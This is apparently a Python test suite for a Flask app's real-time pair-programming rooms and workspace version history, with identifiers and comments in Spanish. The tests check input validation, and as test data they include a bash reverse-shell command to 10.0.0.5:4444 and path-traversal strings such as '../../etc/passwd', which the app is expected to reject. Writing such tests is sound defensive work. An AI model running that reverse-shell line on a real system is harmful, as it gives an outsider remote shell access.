"""Programar en pareja (relevo de cambios en tiempo real) e historial de versiones de Trabajo."""
import base64
import gzip
import tempfile
import time
import unittest
from pathlib import Path

from flask import g

from models import User, UserWorkspace, db
from servicios import versiones
from tests.test_enganche import Base

B = lambda x: base64.b64encode(x).decode()


class ParejaTest(Base):
    def setUp(self):
        super().setUp()
        self.app.config["ALMACEN_ARCHIVOS"] = tempfile.mkdtemp()
        self.luis = self.cliente("luis@example.com", "Luis")

    def test_sala_relevo_cambios_chat_y_cursor(self):
        r = self.post(self.ana, "/api/pareja/", {"titulo": "Tarea", "estado": B(b"inicial")})
        self.assertEqual(r.status_code, 201, r.get_json())
        codigo = r.get_json()["sala"]["codigo"]
        d = self.get(self.luis, f"/api/pareja/{codigo}").get_json()["sala"]
        self.assertEqual(len(d["personas"]), 2)
        self.assertNotEqual(d["personas"][0]["color"], d["personas"][1]["color"])
        # Luis entra: recibe el documento inicial
        g.pop("_login_user", None)
        r = self.luis.get(f"/api/pareja/{codigo}/recibir?desde=0&esperar=0").get_json()
        self.assertEqual(r["estado"], B(b"inicial"))
        hasta = r["hasta"]
        # Ana escribe, Luis lo recibe (long polling que despierta)
        self.post(self.ana, f"/api/pareja/{codigo}/enviar", {"update": B(b"cambio-1"), "awareness": B(b"cursor-ana"), "mensaje": "hola"})
        g.pop("_login_user", None)
        r = self.luis.get(f"/api/pareja/{codigo}/recibir?desde={hasta}&chat=0&esperar=0").get_json()
        self.assertEqual(r["updates"], [B(b"cambio-1")])
        self.assertTrue(any(m["texto"] == "hola" for m in r["chat"]))
        self.assertEqual(list(r["aw"].values()), [B(b"cursor-ana")])
        # Basura: rechazada
        self.assertEqual(self.post(self.ana, f"/api/pareja/{codigo}/enviar", {"update": "no es base64!!"}).status_code, 400)
        # Compactar
        self.assertEqual(self.post(self.ana, f"/api/pareja/{codigo}/compactar", {"estado": B(b"todo"), "hasta": r["hasta"]}).status_code, 200)
        g.pop("_login_user", None)
        r2 = self.luis.get(f"/api/pareja/{codigo}/recibir?desde=0&esperar=0").get_json()
        self.assertEqual(r2["estado"], B(b"todo"))
        # Solo el dueño cierra la sala para todos
        self.post(self.luis, f"/api/pareja/{codigo}/cerrar")
        self.assertEqual(self.get(self.ana, f"/api/pareja/{codigo}").status_code, 200)
        self.post(self.ana, f"/api/pareja/{codigo}/cerrar")
        self.assertEqual(self.get(self.luis, f"/api/pareja/{codigo}").status_code, 404)

    def test_guardar_en_trabajo(self):
        r = self.post(self.ana, "/api/pareja/guardar-en-trabajo", {"carpeta": "pareja/tarea", "archivos": {"main.py": "print(1)", "web/index.html": "<h1>x</h1>"}})
        self.assertEqual(r.status_code, 200, r.get_json())
        from rutas.trabajo import leer_proyecto
        with self.app.test_request_context():
            p = leer_proyecto(UserWorkspace.query.filter_by(usuario_id=self.uid).one())
        self.assertEqual(p["files"]["pareja/tarea/main.py"], "print(1)")
        self.assertIn("pareja/tarea/web", p["folders"])
        self.assertEqual(self.post(self.ana, "/api/pareja/guardar-en-trabajo", {"carpeta": "../x", "archivos": {"a": "b"}}).status_code, 400)
        self.assertEqual(self.post(self.ana, "/api/pareja/guardar-en-trabajo", {"carpeta": "x", "archivos": {"a.sh": "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"}}).status_code, 400)


class VersionesTest(Base):
    def test_historial_cada_10_minutos_y_manual(self):
        d = Path(tempfile.mkdtemp()) / "7"
        d.mkdir()
        ruta = d / "proyecto.json"
        ruta.write_text('{"files": {"a.py": "v1"}}')
        self.assertIsNotNone(versiones.guardar(ruta))
        ruta.write_text('{"files": {"a.py": "v2"}}')
        self.assertIsNone(versiones.guardar(ruta))                   # menos de 10 minutos: no
        ident = versiones.guardar(ruta, "manual", "antes del examen", forzar=True)
        lista = versiones.listar(ruta)
        self.assertEqual([v["motivo"] for v in lista], ["manual", "auto"])
        self.assertEqual(lista[0]["nombre"], "antes del examen")
        self.assertEqual(versiones.leer(ruta, ident)["files"]["a.py"], "v2")
        self.assertIsNone(versiones.leer(ruta, "../../etc/passwd"))
        # Poda: las automáticas de hace más de 30 días se borran
        viejo = d / "_versiones" / f"{int((time.time() - 40 * 86400) * 1000)}-auto.json.gz"
        with gzip.open(viejo, "wb") as f:
            f.write(b"{}")
        versiones.podar(d / "_versiones")
        self.assertFalse(viejo.exists())

    def test_rutas_api(self):
        self.app.config["ALMACEN_ARCHIVOS"] = tempfile.mkdtemp()
        from rutas.trabajo import _escribir_proyecto, dueno_de
        u = db.session.get(User, self.uid)
        with self.app.test_request_context():
            _escribir_proyecto(self.uid, {"files": {"a.py": "uno"}, "folders": [], "git": {}, "_dueno": dueno_de(u)})
            _escribir_proyecto(self.uid, {"files": {"a.py": "dos"}, "folders": [], "git": {}, "_dueno": dueno_de(u)})
        lista = self.get(self.ana, "/api/trabajo/versiones").get_json()["versiones"]
        self.assertEqual(len(lista), 1)
        self.assertEqual(self.get(self.ana, f"/api/trabajo/versiones/{lista[0]['id']}").get_json()["files"]["a.py"], "uno")
        self.assertEqual(self.post(self.ana, "/api/trabajo/versiones", {"nombre": "mi punto"}).status_code, 201)
        self.assertEqual(len(self.get(self.ana, "/api/trabajo/versiones").get_json()["versiones"]), 2)


if __name__ == "__main__":
    unittest.main()
